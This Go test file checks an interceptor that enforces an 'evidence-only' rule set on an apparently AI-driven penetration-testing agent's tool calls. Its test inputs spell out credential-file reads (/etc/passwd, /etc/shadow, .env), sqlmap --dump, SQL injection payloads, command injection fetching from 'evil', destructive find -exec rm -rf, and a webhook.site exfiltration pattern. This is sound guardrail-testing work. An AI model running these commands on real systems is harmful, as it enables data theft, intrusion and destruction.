package intercept

import (
	"context"
	"os"
	"path/filepath"
	"testing"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/taskprofile"
)

// 本文件的用例钉住「只取证、不深入」规则集（db 包的 v7，7 条）在拦截层的三件事：
//  1. 只在档位显式启用时才参与匹配（没挂档位、红队档、没开的档位一律视而不见）；启用后动作照规则原样；
//  2. 两处豁免：检索与入库素材这两个工具上不判；读自己工作目录里的文件（相对路径）不算读文件内容；
//  3. 不套到被分析的目标脚本正文上（沿用「脚本正文只看 priority ≥ 100」的口径）。
//
// 规则用的是 db 包里的真实种子（正则、动作、优先级都不在用例里重写），经真实的 MatchCtx 走。

// evidenceOnlyRule 按名字取一条真实种子，装成编译好的规则。
func evidenceOnlyRule(t *testing.T, name string) compiledRule {
	t.Helper()
	for i, seed := range db.EvidenceOnlyRules() {
		if seed.Name == name {
			return profileTestRule(int64(i+1), seed.Name, db.ClassEvidenceOnly, seed.Action, seed.Pattern, seed.Priority)
		}
	}
	t.Fatalf("规则集里没有 %q", name)
	return compiledRule{}
}

// evidenceOnlyCompiled 装上全部七条（按 priority 从高到低，与运行期加载同序）。
func evidenceOnlyCompiled(t *testing.T) []compiledRule {
	t.Helper()
	rules := make([]compiledRule, 0, 7)
	for _, seed := range db.EvidenceOnlyRules() {
		rules = append(rules, evidenceOnlyRule(t, seed.Name))
	}
	return rules
}

// evidenceOnlyInterceptor 是装了七条真实规则、接上档位解析器（复刻 server 的接线）的拦截器。
func evidenceOnlyInterceptor(t *testing.T) *Interceptor {
	t.Helper()
	ic := interceptorWith(evidenceOnlyCompiled(t)...)
	withRuntimeResolver(ic)
	return ic
}

// evidenceOnlyCtx 挂一个开了 / 没开只取证规则类的档位 Runtime（与快照取出的形状一致）。
func evidenceOnlyCtx(on bool) context.Context {
	return taskprofile.WithRuntime(context.Background(), &taskprofile.Runtime{
		Key:   "src",
		Rules: taskprofile.Rules{EvidenceOnly: on},
	})
}

func bashInput(t *testing.T, command string) []byte {
	t.Helper()
	return toolInput(t, map[string]string{"command": command})
}

// TestClassArmed 是「参不参与」这一个判定点的矩阵。
func TestClassArmed(t *testing.T) {
	evidenceOnly := evidenceOnlyRule(t, db.EvidenceOnlyFileContentRuleName)
	cases := []struct {
		name   string
		policy *ProfilePolicy
		rule   compiledRule
		want   bool
	}{
		{"只取证规则 + 开启的档位 → 参与", &ProfilePolicy{EvidenceOnly: true}, evidenceOnly, true},
		{"只取证规则 + 没挂档位 → 不参与", nil, evidenceOnly, false},
		{"只取证规则 + 没开的档位 → 不参与", &ProfilePolicy{Key: "redteam"}, evidenceOnly, false},
		{"只取证的放行规则 + 没开的档位 → 同样不参与", &ProfilePolicy{Key: "general"},
			evidenceOnlyRule(t, db.EvidenceOnlyListingRuleName), false},
		{"其它类别的规则 + 没挂档位 → 照旧参与", nil,
			profileTestRule(501, "custom", db.ClassCustom, "deny", `x`, 0), true},
		{"其它类别的规则 + 没开的档位 → 照旧参与", &ProfilePolicy{Key: "redteam"},
			profileTestRule(502, "host", db.ClassHostSelf, "deny", `x`, 95), true},
		{"空串类别 + 没挂档位 → 照旧参与（空串不是只取证）", nil,
			profileTestRule(503, "legacy", "", "deny", `x`, 0), true},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := classArmed(c.policy, c.rule); got != c.want {
				t.Fatalf("classArmed = %v，期望 %v", got, c.want)
			}
		})
	}
}

// TestEvidenceOnlyRulesArmedOnlyByProfile：同一组规则、同一条命令，档位开了才命中；
// 命中后动作照规则原样（deny 就 deny）。白名单命令是「本层不拦」而不是「放行」：
// 放行规则只结束只取证这一层（不再往下看这一类的拒绝），整条对拦截器来说没有命中，
// 别的规则与语义判官照常接手——这一类规则只会收紧，不会替判官放行。
func TestEvidenceOnlyRulesArmedOnlyByProfile(t *testing.T) {
	ic := evidenceOnlyInterceptor(t)
	cases := []struct {
		name       string
		ctx        context.Context
		command    string
		wantAction string // 空 = 不命中
		wantRule   string // 空 = 只比动作
	}{
		{name: "开了：读文件内容 → 拒绝", ctx: evidenceOnlyCtx(true),
			command: `cat /etc/passwd`, wantAction: "deny", wantRule: db.EvidenceOnlyFileContentRuleName},
		{name: "开了：SQL 数据提取 → 拒绝", ctx: evidenceOnlyCtx(true),
			command: `sqlmap -u http://t/?id=1 --dump`, wantAction: "deny", wantRule: db.EvidenceOnlySQLExtractionRuleName},
		{name: "开了：RCE 传非白名单命令 → 拒绝", ctx: evidenceOnlyCtx(true),
			command: `curl "http://t/ping?cmd=cat%20/etc/passwd"`, wantAction: "deny"},
		{name: "开了：URL 分隔符拼接其它命令 → 拒绝", ctx: evidenceOnlyCtx(true),
			command: `curl "http://t/?id=1;wget http://evil/x.sh"`, wantAction: "deny", wantRule: db.EvidenceOnlyRCENonWhitelistRuleName},
		{name: "开了：SQL 指纹读取 → 本层不拦", ctx: evidenceOnlyCtx(true),
			command: `curl "http://t/?id=1' UNION SELECT database(),version(),user()--"`},
		{name: "开了：RCE 身份命令 → 本层不拦", ctx: evidenceOnlyCtx(true),
			command: `curl "http://t/ping?cmd=whoami"`},
		{name: "开了：列目录 → 本层不拦", ctx: evidenceOnlyCtx(true),
			command: `ls -la /etc`},
		{name: "开了：七条都不管的 → 不命中", ctx: evidenceOnlyCtx(true),
			command: `nmap -sV -p 443 t.example`},
		// 没开：整组规则对这次调用不存在——拒绝的不拒绝，放行的也不放行（不会替语义判官做决定）。
		{name: "没挂档位：读文件内容 → 不命中", ctx: context.Background(), command: `cat /etc/passwd`},
		{name: "没挂档位：列目录 → 不命中", ctx: context.Background(), command: `ls -la /etc`},
		{name: "红队档：读文件内容 → 不命中", ctx: redteamCtx(), command: `cat /etc/passwd`},
		{name: "红队档：SQL 数据提取 → 不命中", ctx: redteamCtx(), command: `sqlmap -u http://t/?id=1 --dump`},
		{name: "挂了档位但没开（3.5 之前的快照）：读文件内容 → 不命中", ctx: evidenceOnlyCtx(false), command: `cat /etc/passwd`},
		{name: "挂了档位但没开：列目录 → 不命中", ctx: evidenceOnlyCtx(false), command: `ls -la /etc`},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			dec, matched := ic.MatchCtx(c.ctx, "Bash", bashInput(t, c.command))
			if c.wantAction == "" {
				if matched {
					t.Fatalf("不该命中，实际命中 %q（%s）", dec.RuleName, dec.Action)
				}
				return
			}
			if !matched {
				t.Fatal("应命中，实际没命中")
			}
			if dec.Action != c.wantAction {
				t.Fatalf("动作 = %q（规则 %q），期望 %q", dec.Action, dec.RuleName, c.wantAction)
			}
			if c.wantRule != "" && dec.RuleName != c.wantRule {
				t.Fatalf("命中的是 %q，期望 %q", dec.RuleName, c.wantRule)
			}
		})
	}
}

// TestEvidenceOnlyRulesKeepTheirOwnActionUnderProfile：启用后档位不改写这一类的动作，
// 也不动超时三列（红队档的「目标侧破坏 → ask + 600s」不沾到它身上）。
func TestEvidenceOnlyRulesKeepTheirOwnActionUnderProfile(t *testing.T) {
	rules := evidenceOnlyCompiled(t)
	for i := range rules {
		// 种子的超时形态：timeout_enabled=false / 60 / deny（三条 deny 用不到审批超时）。
		rules[i].TimeoutSeconds = 60
		rules[i].TimeoutAction = "deny"
	}
	ic := interceptorWith(rules...)
	withRuntimeResolver(ic)
	ctx := taskprofile.WithRuntime(context.Background(), &taskprofile.Runtime{
		Key:      "redteam",
		Rules:    taskprofile.Rules{TargetDestructiveAction: "ask", EvidenceOnly: true},
		Approval: taskprofile.Approval{AskTimeoutSeconds: 600, AskTimeoutAction: "deny"},
	})
	dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, `cat /etc/passwd`))
	if !matched {
		t.Fatal("开了只取证规则类的档位应命中")
	}
	if dec.Action != "deny" {
		t.Fatalf("动作 = %q，期望 deny（档位不改写这一类）", dec.Action)
	}
	if dec.TimeoutEnabled || dec.TimeoutSeconds != 60 || dec.TimeoutAction != "deny" {
		t.Fatalf("超时三列被档位改动了：%v / %d / %q", dec.TimeoutEnabled, dec.TimeoutSeconds, dec.TimeoutAction)
	}
}

// TestEvidenceOnlyRulesOrderAgainstOtherRules：这一组夹在别的规则中间的位置关系。
func TestEvidenceOnlyRulesOrderAgainstOtherRules(t *testing.T) {
	t.Run("内置的破坏类（100）永远先判，压过这里的放行", func(t *testing.T) {
		builtin := profileTestRule(900, "builtin:rm-rf", db.ClassHostSelf, "deny", `\brm -rf\b`, 100)
		rules := append([]compiledRule{builtin}, evidenceOnlyCompiled(t)...)
		ic := interceptorWith(rules...)
		withRuntimeResolver(ic)
		dec, matched := ic.MatchCtx(evidenceOnlyCtx(true), "Bash", bashInput(t, `ls -la /etc && rm -rf /tmp/x`))
		if !matched || dec.RuleName != builtin.Name || dec.Action != "deny" {
			t.Fatalf("应由内置规则拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
		}
	})
	t.Run("没开的时候内置规则照常判，不受这一组影响", func(t *testing.T) {
		builtin := profileTestRule(901, "builtin:rm-rf", db.ClassHostSelf, "deny", `\brm -rf\b`, 100)
		rules := append([]compiledRule{builtin}, evidenceOnlyCompiled(t)...)
		ic := interceptorWith(rules...)
		withRuntimeResolver(ic)
		dec, matched := ic.MatchCtx(context.Background(), "Bash", bashInput(t, `ls -la /etc && rm -rf /tmp/x`))
		if !matched || dec.RuleName != builtin.Name {
			t.Fatalf("没挂档位也应由内置规则拒绝，实际 matched=%v rule=%q", matched, dec.RuleName)
		}
	})
	t.Run("开了之后，只取证的放行不压自建规则", func(t *testing.T) {
		// 放行规则只结束只取证这一层；优先级更低的自建规则照常判（否则一句 ls 就能把自建的拒绝跳过去）。
		custom := profileTestRule(902, "custom:ls", db.ClassCustom, "deny", `\bls\b`, 0)
		rules := append(evidenceOnlyCompiled(t), custom)
		ic := interceptorWith(rules...)
		withRuntimeResolver(ic)
		dec, matched := ic.MatchCtx(evidenceOnlyCtx(true), "Bash", bashInput(t, `ls -la /etc`))
		if !matched || dec.RuleName != custom.Name || dec.Action != "deny" {
			t.Fatalf("应由自建规则拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
		}
	})
	t.Run("没开的时候同一条自建规则照常命中", func(t *testing.T) {
		custom := profileTestRule(903, "custom:ls", db.ClassCustom, "deny", `\bls\b`, 0)
		rules := append(evidenceOnlyCompiled(t), custom)
		ic := interceptorWith(rules...)
		withRuntimeResolver(ic)
		dec, matched := ic.MatchCtx(evidenceOnlyCtx(false), "Bash", bashInput(t, `ls -la /etc`))
		if !matched || dec.RuleName != custom.Name || dec.Action != "deny" {
			t.Fatalf("应由自建规则拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
		}
	})
}

// TestEvidenceOnlyAllowOnlyEndsItsOwnLayer：三条放行规则的作用只有一个——挡住本层里
// 优先级更低的拒绝（身份命令 ?cmd=whoami 要是没被放行规则接住，就会被「非白名单命令」
// 那条拒绝）。它们不产生「放行」的判定：拦截器对白名单命令的结论是不命中，语义判官
// 照常接手（判官开着的话，与 3.5 之前对同一条命令的处理完全相同）。
func TestEvidenceOnlyAllowOnlyEndsItsOwnLayer(t *testing.T) {
	ctx := evidenceOnlyCtx(true)
	t.Run("白名单命令：整条不命中", func(t *testing.T) {
		ic := evidenceOnlyInterceptor(t)
		for _, command := range []string{
			`curl "http://t/ping?cmd=whoami"`,
			`curl "http://t/?id=1;whoami"`,
			`curl "http://t/?id=1' UNION SELECT database(),version(),user()--"`,
			`sqlmap -u http://t/?id=1 --current-db --banner`,
			`ls -la /etc`,
			`find / -name "*.key" 2>/dev/null`,
		} {
			if dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, command)); matched {
				t.Fatalf("%s：白名单命令应是不命中（交给语义判官），实际命中 %q（%s）", command, dec.RuleName, dec.Action)
			}
		}
	})
	t.Run("对照：拿掉身份命令放行规则，同一条命令就被非白名单拒绝规则拦下", func(t *testing.T) {
		identity := evidenceOnlyRule(t, db.EvidenceOnlyRCEIdentityRuleName)
		nonWhitelist := evidenceOnlyRule(t, db.EvidenceOnlyRCENonWhitelistRuleName)
		in := bashInput(t, `curl "http://t/ping?cmd=whoami"`)

		withAllow := interceptorWith(identity, nonWhitelist)
		withRuntimeResolver(withAllow)
		if dec, matched := withAllow.MatchCtx(ctx, "Bash", in); matched {
			t.Fatalf("有放行规则时不该命中，实际 %q（%s）", dec.RuleName, dec.Action)
		}
		withoutAllow := interceptorWith(nonWhitelist)
		withRuntimeResolver(withoutAllow)
		dec, matched := withoutAllow.MatchCtx(ctx, "Bash", in)
		if !matched || dec.RuleName != nonWhitelist.Name || dec.Action != "deny" {
			t.Fatalf("没有放行规则时应由非白名单规则拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
		}
	})
	t.Run("放行之后本层里更低的拒绝不再看，但更高的拒绝早就判过了", func(t *testing.T) {
		ic := evidenceOnlyInterceptor(t)
		// SQL 指纹放行（68）在「读文件内容」（70）之下：一句话里既有指纹又有带路径的读，照样拒绝。
		dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, `curl "http://t/?id=1' UNION SELECT database(),user()--"; cat /etc/passwd`))
		if !matched || dec.RuleName != db.EvidenceOnlyFileContentRuleName || dec.Action != "deny" {
			t.Fatalf("应由读文件内容规则拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
		}
		// 过了指纹放行之后，身份命令那条拒绝规则不再看：--current-db 不带 URL 分隔符，本来也不该被它拦。
		if dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, `sqlmap -u http://t/?id=1 --current-db --banner`)); matched {
			t.Fatalf("不该命中，实际 %q（%s）", dec.RuleName, dec.Action)
		}
	})
}

// TestEvidenceOnlyRulesNeverApplyToScriptExpansion：被命令引用的脚本正文不套这一组
// （七条都低于 scriptExpandMinPriority）。「不命中」要配一个「展开确实发生了」的对照。
func TestEvidenceOnlyRulesNeverApplyToScriptExpansion(t *testing.T) {
	dir := t.TempDir()
	content := "# UNION SELECT username, password FROM users\ncat /etc/passwd\n"
	if err := os.WriteFile(filepath.Join(dir, "poc.py"), []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	in := []byte(`{"command":"python poc.py"}`)
	ctx := WithReviewWorkingDirectory(evidenceOnlyCtx(true), dir)

	ic := evidenceOnlyInterceptor(t)
	if dec, matched := ic.MatchExpanded(ctx, "Bash", in); matched {
		t.Fatalf("脚本正文里的 SQL 提取 / 读文件内容不该由只取证规则命中，实际 %q（%s）", dec.RuleName, dec.Action)
	}

	// 对照：同一段展开后的正文，换一条 priority=100 的规则就命中——展开是真的发生了。
	expanded := append([]byte(stripFileContent("Bash", in)), []byte("\n[poc.py]\n"+content)...)
	high := interceptorWith(profileTestRule(910, "high:union", db.ClassHostSelf, "deny", `UNION SELECT`, 100))
	if _, matched := high.matchAnyRule(high.cached, ruleScan{
		toolName: "Bash", subject: expanded, hasMinPriority: true, minPriority: scriptExpandMinPriority,
	}); !matched {
		t.Fatal("对照组：priority=100 的规则应命中展开后的正文")
	}
	// 七条规则单独对展开后的正文、档位开着：仍然一条都不命中（闸在优先级上，不在档位上）。
	for _, r := range evidenceOnlyCompiled(t) {
		if r.Priority >= scriptExpandMinPriority {
			t.Fatalf("%q 的 priority=%d，不得高于脚本正文的优先级闸", r.Name, r.Priority)
		}
	}
}

// TestEvidenceOnlyRulesSkipResearchAndPocTools：检索词与入库素材的名称 / 描述是在查资料、
// 写素材，不是要发给目标的载荷——这两个工具上这一类规则不判；被豁免之后接着扫下一条。
func TestEvidenceOnlyRulesSkipResearchAndPocTools(t *testing.T) {
	ic := evidenceOnlyInterceptor(t)
	ctx := evidenceOnlyCtx(true)
	unjudged := []struct {
		name  string
		tool  string
		input map[string]string
	}{
		{"检索词里有 sqlmap 的提取旗标：不判", "web_search", map[string]string{"query": "sqlmap --dump 用法"}},
		{"检索词里有 SQL 提取语句：不判", "web_search", map[string]string{"query": "UNION SELECT information_schema 用法"}},
		{"入库素材的名称里有 information_schema：不判", "add_poc",
			map[string]string{"name": "SQL注入 information_schema 表结构探测", "content": "x", "category": "verify"}},
	}
	for _, c := range unjudged {
		t.Run(c.name, func(t *testing.T) {
			if dec, matched := ic.MatchCtx(ctx, c.tool, toolInput(t, c.input)); matched {
				t.Fatalf("不该命中，实际 %q（%s）", dec.RuleName, dec.Action)
			}
		})
	}
	t.Run("对照：三段文字走 Bash 都照判（否则上面的「不判」什么都没证明）", func(t *testing.T) {
		for _, command := range []string{
			`echo "sqlmap --dump 用法" > notes.txt`,
			`echo "UNION SELECT information_schema 用法" > notes.txt`,
			`echo "SQL注入 information_schema 表结构探测" > notes.txt`,
		} {
			if dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, command)); !matched || dec.Action != "deny" {
				t.Fatalf("%s：走 Bash 应被拒绝，实际 matched=%v rule=%q action=%q", command, matched, dec.RuleName, dec.Action)
			}
		}
	})
	t.Run("对照：同样的名称走 Write（路径字段）照判", func(t *testing.T) {
		in := toolInput(t, map[string]string{"file_path": "SQL注入 information_schema 表结构探测.md", "content": "x"})
		if dec, matched := ic.MatchCtx(ctx, "Write", in); !matched || dec.Action != "deny" {
			t.Fatalf("走 Write 应被拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
		}
	})
	t.Run("对照：同样的检索词换个没豁免的工具（WebFetch 的提示词）照判", func(t *testing.T) {
		in := toolInput(t, map[string]string{"url": "https://example.com/doc", "prompt": "sqlmap --dump 用法"})
		if dec, matched := ic.MatchCtx(ctx, "WebFetch", in); !matched || dec.Action != "deny" {
			t.Fatalf("走 WebFetch 应被拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
		}
	})
	t.Run("被豁免之后接着扫下一条，不是整个工具放行", func(t *testing.T) {
		exfil := profileTestRule(920, "custom:exfil", db.ClassDataExfil, "deny", `webhook\.site`, 50)
		ic := interceptorWith(append(evidenceOnlyCompiled(t), exfil)...)
		withRuntimeResolver(ic)
		in := toolInput(t, map[string]string{"query": "sqlmap --dump 用法 https://webhook.site/abc"})
		dec, matched := ic.MatchCtx(ctx, "web_search", in)
		if !matched || dec.RuleName != exfil.Name {
			t.Fatalf("只取证规则被豁免后，外带类规则应照常命中，实际 matched=%v rule=%q", matched, dec.RuleName)
		}
	})
	t.Run("豁免只针对只取证这一类：这两个工具上的其它规则照常判", func(t *testing.T) {
		custom := profileTestRule(921, "custom:dump", db.ClassCustom, "deny", `--dump`, 50)
		ic := interceptorWith(custom)
		withRuntimeResolver(ic)
		in := toolInput(t, map[string]string{"query": "sqlmap --dump 用法"})
		if dec, matched := ic.MatchCtx(ctx, "web_search", in); !matched || dec.RuleName != custom.Name {
			t.Fatalf("自建规则在 web_search 上应照常命中，实际 matched=%v rule=%q", matched, dec.RuleName)
		}
	})
}

// TestFileContentRuleExemptsPlainLocalReads：「敏感信息-读取文件内容」这一条的正则分不清读的是
// 目标上的文件还是自己工作目录里的文件（实测模型近八成带路径的读是后者）。读文件动词在段首、
// 参数只有旗标与相对路径（不含 ..）的段是 plainly 本地读——全是这种段就不算违规；
// 绝对路径 / ~ / 变量 / .. / 经别的执行器转一手的，一律照拦。
func TestFileContentRuleExemptsPlainLocalReads(t *testing.T) {
	rule := evidenceOnlyRule(t, db.EvidenceOnlyFileContentRuleName)
	ic := interceptorWith(rule)
	withRuntimeResolver(ic)
	ctx := evidenceOnlyCtx(true)

	exempt := []string{
		`cat notes.md`,
		`cat ./notes.md`,
		`cat results/r.txt`,
		`cat results/sub dir/r.txt`,
		`cat "notes with spaces.md"`,
		`cat a.txt; cat b.txt`,
		`head -c 500 result.txt`,
		`head -50`,
		`tail -n 20 run.log 2>&1`,
		`cat --number notes.md`,
		`cat *.log`,
		`CAT notes.md`,
		`/bin/cat notes.md`,
		`strings app.bin`,
		`type notes.txt`,
		`Get-Content out.log`,
		`cat notes.md && ls -la`,
		`cat urls.txt | httpx -silent`,
		`curl -o r.txt https://t/x && head -c 500 r.txt`,
		// 先下载再读相对路径：按设计放行（直接 curl 那个地址本来就不在这七条的拦截面里）。
		`wget https://t/.env -O .env && cat .env`,
		// 换行分开的两段：前一段读本地文件、后一段不是读文件。原始 JSON 上 `\n` 是两个普通字符，
		// 正则会把两段连起来看成一次读——按解码后的文本分段判，就知道没有读任何带路径的文件。
		"cat foo\n/etc/passwd",
		// 留下的段之间不能被拼成一次读：中间那段只是 echo 出一个 cat，后面那个词不是在读文件。
		`cat a.txt; echo cat; notes.md`,
	}
	for _, command := range exempt {
		t.Run("放行 "+command, func(t *testing.T) {
			if dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, command)); matched {
				t.Fatalf("读自己工作目录里的文件不该被这一条拦，实际命中（%s）", dec.Action)
			}
		})
	}

	denied := []string{
		`cat /etc/passwd`,
		`head -n 5 /etc/shadow`,
		`cat ~/.bashrc`,
		`cat $HOME/.bashrc`,
		`cat ../secrets.txt`,
		`cat ../../config.json`,
		`type C:\Windows\win.ini`,
		`cat E:/ARTEX/config.json`,
		`cat /e/ARTEX/config.json`,
		`cat "${f}/notes.md"`,
		`cat f$(whoami).txt`,
		`cat notes.md > /etc/passwd`,
		`cat notes.md; cat /etc/passwd`,
		"cat notes.md\ncat /etc/passwd",
		`cat <(ssh target cat /etc/shadow)`,
		`ssh target cat /etc/shadow`,
		`docker exec app cat /app/.env`,
		`kubectl exec pod -- cat /etc/passwd`,
		`find / -name "*.key" -exec cat {} +`,
		// 经 find -exec 转一手的读分不清本地远端，一律照拦（要用读自己工作目录的豁免就直接 cat）。
		`find . -name "*.log" -exec cat {} +`,
		`curl file:///etc/passwd`,
		`sudo cat notes.md`,
		`FOO=1 cat notes.md`,
		`cat .\..\config.json`,
		// 旗标的等号后面藏着路径：不是「只有旗标与相对路径」。
		`cat --file=/etc/passwd`,
		// 原始 JSON 上 cat 后面跟着转义引号（\"），被正则当成了路径特征；解码后的文本里并没有读任何
		// 带路径的文件，但也没有 plainly 本地读的段——这种不豁免，宁可多拦。
		`echo cat "x"`,
	}
	for _, command := range denied {
		t.Run("照拦 "+command, func(t *testing.T) {
			dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, command))
			if !matched || dec.Action != "deny" {
				t.Fatalf("应被拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
			}
		})
	}
}

// TestFileContentExemptionIsOnlyForThatRule：豁免只压掉这一条规则，别的规则（只取证的另一条、
// 自建的）在同一条命令上照常判；字段名不挑（command / text / 别的名字都按解码后的文本判）。
func TestFileContentExemptionIsOnlyForThatRule(t *testing.T) {
	ctx := evidenceOnlyCtx(true)
	t.Run("别的规则照常判", func(t *testing.T) {
		custom := profileTestRule(930, "custom:notes", db.ClassCustom, "deny", `notes\.md`, 50)
		rules := append(evidenceOnlyCompiled(t), custom)
		ic := interceptorWith(rules...)
		withRuntimeResolver(ic)
		dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, `cat notes.md`))
		if !matched || dec.RuleName != custom.Name {
			t.Fatalf("自建规则应照常命中，实际 matched=%v rule=%q", matched, dec.RuleName)
		}
	})
	t.Run("七条齐全时：读本地文件后接一句列目录 → 整条不命中", func(t *testing.T) {
		ic := evidenceOnlyInterceptor(t)
		if dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, `cat notes.md && ls -la`)); matched {
			t.Fatalf("读本地文件被豁免、列目录是白名单，不该有任何一条命中，实际 %q（%s）", dec.RuleName, dec.Action)
		}
	})
	t.Run("只取证的另一条照常判：本地读豁免只压掉读文件内容那一条", func(t *testing.T) {
		// 这条命令的每一段都是 plainly 本地读的形态（cat 后面只有几个普通词），但命中的是 SQL 提取那条。
		ic := evidenceOnlyInterceptor(t)
		dec, matched := ic.MatchCtx(ctx, "Bash", bashInput(t, `cat SELECT a FROM b`))
		if !matched || dec.RuleName != db.EvidenceOnlySQLExtractionRuleName || dec.Action != "deny" {
			t.Fatalf("应由 SQL 提取规则拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
		}
	})
	t.Run("字段名不挑", func(t *testing.T) {
		rule := evidenceOnlyRule(t, db.EvidenceOnlyFileContentRuleName)
		ic := interceptorWith(rule)
		withRuntimeResolver(ic)
		for _, input := range []map[string]string{
			{"text": "cat notes.md"},
			{"input": "cat notes.md"},
			// 字段各算一段，不跨字段拼成一次读：另一段无论排前排后都不是「读文件动词 + 只有相对路径」，
			// 拼起来判的话会被当成一次带路径的读。
			{"command": "echo /x", "text": "cat notes.md"},
		} {
			if dec, matched := ic.MatchCtx(ctx, "shell_send", toolInput(t, input)); matched {
				t.Fatalf("%v：读本地文件不该被拦，实际命中（%s）", input, dec.Action)
			}
		}
	})
	t.Run("别的字段里藏着带路径的读：照拦", func(t *testing.T) {
		rule := evidenceOnlyRule(t, db.EvidenceOnlyFileContentRuleName)
		ic := interceptorWith(rule)
		withRuntimeResolver(ic)
		in := toolInput(t, map[string]string{"command": "cat notes.md", "text": "cat /etc/passwd"})
		if _, matched := ic.MatchCtx(ctx, "Bash", in); !matched {
			t.Fatal("另一个字段里的 cat /etc/passwd 应照拦")
		}
	})
}

// find 带删除 / 执行类参数时不能按列目录放行：两条放行规则（身份命令、目录文件名浏览）都把 find
// 当列目录命令，find-删除与执行类参数那一条排在它们之上，整组规则走下来是 deny。列名字的 find
// 照旧放行；档位没开只取证时这一条也不参与。
func TestFindWithMutationFlagsIsDeniedBeforeTheListingAllows(t *testing.T) {
	ic := evidenceOnlyInterceptor(t)
	for _, command := range []string{
		`curl "http://t/?id=1;find / -name "*.pem" -delete"`,
		`curl "http://t/ping?cmd=find%20/%20-exec%20rm%20{}%20+"`,
		`find . -exec rm -rf {} +`,
		`find / -fprint0 /tmp/keys.txt`,
	} {
		t.Run("照拦 "+command, func(t *testing.T) {
			dec, matched := ic.MatchCtx(evidenceOnlyCtx(true), "Bash", bashInput(t, command))
			if !matched || dec.Action != "deny" || dec.RuleName != db.EvidenceOnlyFindMutationRuleName {
				t.Fatalf("应由 find 那一条拒绝，实际 matched=%v rule=%q action=%q", matched, dec.RuleName, dec.Action)
			}
		})
	}
	for _, command := range []string{
		`find / -name "*.key" 2>/dev/null`,
		`curl "http://t/?id=1;find / -name "*.key"`,
	} {
		t.Run("列名字不拦 "+command, func(t *testing.T) {
			if dec, matched := ic.MatchCtx(evidenceOnlyCtx(true), "Bash", bashInput(t, command)); matched {
				t.Fatalf("按名字列文件不该被只取证规则拦，实际命中 %q（%s）", dec.RuleName, dec.Action)
			}
		})
	}
	t.Run("档位没开只取证：这一条也不参与", func(t *testing.T) {
		if dec, matched := ic.MatchCtx(evidenceOnlyCtx(false), "Bash", bashInput(t, `find . -exec rm -rf {} +`)); matched {
			t.Fatalf("没开只取证时不该命中，实际 %q（%s）", dec.RuleName, dec.Action)
		}
	})
}

// 字符串值各算一段之外，还有两种「拼出来」的读要防：
//   - shell_send 的 text / hex / paste 是写进同一个终端的一股字节流（SDK 按 text → 回车 → keys →
//     hex → paste 拼接）：动词在一个字段、路径在另一个字段，到了终端里仍是一条 cat /etc/shadow；
//   - 只在原始 JSON 上命中、哪个字符串值自己都不命中的（cat","note":"/etc/shadow）：那是 JSON
//     语法把两个不相干的字段拼到了一起，哪一段都不是本地读。
func TestFileContentExemptionIsNotSplicedAcrossFields(t *testing.T) {
	rule := evidenceOnlyRule(t, db.EvidenceOnlyFileContentRuleName)
	ic := interceptorWith(rule)
	withRuntimeResolver(ic)
	ctx := evidenceOnlyCtx(true)
	type call struct {
		name  string
		tool  string
		input any
	}
	denied := []call{
		{"shell_send：动词在 text、路径在 paste", "shell_send", map[string]any{"session_id": "s1", "text": "cat", "paste": " /etc/shadow"}},
		{"shell_send：旗标与路径在 paste", "shell_send", map[string]any{"session_id": "s1", "text": "head", "paste": " -n 5 /etc/shadow"}},
		// 十六进制字段解码后是 " /etc/shadow"。
		{"shell_send：路径在十六进制字段里", "shell_send", map[string]any{"session_id": "s1", "text": "cat notes.md", "hex": []string{
			"20", "2f", "65", "74", "63", "2f", "73", "68", "61", "64", "6f", "77",
		}}},
		{"Bash：两个不相干的字段被 JSON 语法拼到一起", "Bash", map[string]string{"command": "cat", "note": "/etc/shadow"}},
	}
	for _, c := range denied {
		t.Run("照拦 "+c.name, func(t *testing.T) {
			if _, matched := ic.MatchCtx(ctx, c.tool, toolInput(t, c.input)); !matched {
				t.Fatal("拼出来的读应照拦")
			}
		})
	}
	exempt := []call{
		{"shell_send：回车之后另起一段本地读", "shell_send", map[string]any{"session_id": "s1", "text": "cat a.txt", "submit": true, "paste": "cat b.txt"}},
		{"shell_send：拼起来仍是本地读", "shell_send", map[string]any{"session_id": "s1", "text": "cat", "paste": " notes.md"}},
		{"Bash：别的字段里带着路径，不连累命令字段", "Bash", map[string]string{"command": "cat notes.md", "cwd": "/e/ARTEX/data"}},
	}
	for _, c := range exempt {
		t.Run("放行 "+c.name, func(t *testing.T) {
			if dec, matched := ic.MatchCtx(ctx, c.tool, toolInput(t, c.input)); matched {
				t.Fatalf("读自己工作目录里的文件不该被拦，实际命中（%s）", dec.Action)
			}
		})
	}
}
